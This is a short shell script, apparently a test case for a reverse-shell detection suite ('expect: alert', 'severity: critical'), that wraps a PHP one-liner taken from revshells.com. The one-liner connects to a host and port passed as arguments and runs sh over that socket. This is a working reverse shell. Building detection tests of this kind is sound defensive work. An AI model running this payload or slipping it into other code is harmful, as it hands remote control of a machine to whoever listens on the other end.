#!/bin/sh
# @file php-exec-fd3.sh
# @brief Php connects and runs sh with its descriptors redirected to descriptor 3, where the connection is expected to be.
# @author Santiago Caicedo
#
# source: revshells.com, PHP exec
# mode: reverse-tcp
# needs: php
# expect: alert
# severity: critical

# The technique takes for granted that the connection is descriptor 3, the first one free in a php that has
# opened nothing else. Where php holds more files it is not, and there is no shell: status 77 says so.
exec php -r '$sock=fsockopen($argv[1],(int)$argv[2]);
if (strpos((string)@readlink("/proc/self/fd/3"),"socket:")!==0) exit(77);
exec("sh <&3 >&3 2>&3");' "$1" "$2"
